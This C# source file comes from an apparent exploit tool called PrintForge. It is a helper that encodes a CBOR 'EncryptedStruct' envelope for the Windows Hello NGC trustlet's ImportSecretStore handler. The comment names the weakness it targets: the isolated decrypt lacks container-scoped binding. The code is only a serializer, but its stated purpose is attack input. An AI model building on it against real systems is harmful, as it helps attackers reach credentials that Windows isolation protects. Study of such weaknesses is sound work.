using System;
using System.IO;
using System.Text;

namespace PrintForge.Support {

    internal static class JsonToCbor {

        //  Build the CBOR EncryptedStruct envelope the trustlet's
        //  Properties::FromCbor<SecretStore> handler recognises:
        //
        //      map(3) {
        //          "version"       : 1,
        //          "type"          : 1,
        //          "encryptedCbor" : "<base64>"
        //      }
        //
        //  Verified against Properties::to_json for EncryptedStruct in
        //  NgcIso.exe.  The on-disk Protectors.json shape is
        //  {"encryptedCbor": "<b64>"} and the trustlet re-uses the same
        //  schema on the RPC wire — the custom from_json<vector<uchar>>
        //  decodes a JSON *text* value as base64.
        //
        //  ImportSecretStore then reads (version, type, encryptedCbor) and
        //  calls DecryptData on the bytes — the IUM decrypt has no
        //  container-scoped AAD, which is the primitive PrintForge exploits.
        public static byte[] BuildEncryptedStructEnvelope(byte[] encryptedCborBytes, int version = 1, int type = 1) {
            using var ms = new MemoryStream();
            var w = new BinaryWriter(ms);

            w.Write((byte)0xA3);                              // map(3)
            WriteText(w, "version");       WriteHead(w, 0, (ulong)version);
            WriteText(w, "type");          WriteHead(w, 0, (ulong)type);
            WriteText(w, "encryptedCbor"); WriteText(w, Convert.ToBase64String(encryptedCborBytes));

            return ms.ToArray();
        }

        static void WriteText(BinaryWriter w, string s) {
            var b = Encoding.UTF8.GetBytes(s);
            WriteHead(w, 3 /* text string */, (ulong)b.Length);
            w.Write(b);
        }

        static void WriteHead(BinaryWriter w, int major, ulong length) {
            var tag = (byte)(major << 5);
            if (length < 24)                w.Write((byte)(tag | (int)length));
            else if (length < 0x100)       { w.Write((byte)(tag | 24)); w.Write((byte)length); }
            else if (length < 0x10000)     { w.Write((byte)(tag | 25)); WriteBE(w, (ushort)length); }
            else if (length < 0x100000000) { w.Write((byte)(tag | 26)); WriteBE(w, (uint)length);  }
            else                           { w.Write((byte)(tag | 27)); WriteBE(w, length);        }
        }

        static void WriteBE(BinaryWriter w, ushort v) {
            w.Write((byte)(v >> 8)); w.Write((byte)v);
        }
        static void WriteBE(BinaryWriter w, uint v) {
            w.Write((byte)(v >> 24)); w.Write((byte)(v >> 16));
            w.Write((byte)(v >>  8)); w.Write((byte)v);
        }
        static void WriteBE(BinaryWriter w, ulong v) {
            w.Write((byte)(v >> 56)); w.Write((byte)(v >> 48));
            w.Write((byte)(v >> 40)); w.Write((byte)(v >> 32));
            w.Write((byte)(v >> 24)); w.Write((byte)(v >> 16));
            w.Write((byte)(v >>  8)); w.Write((byte)v);
        }
    }
}
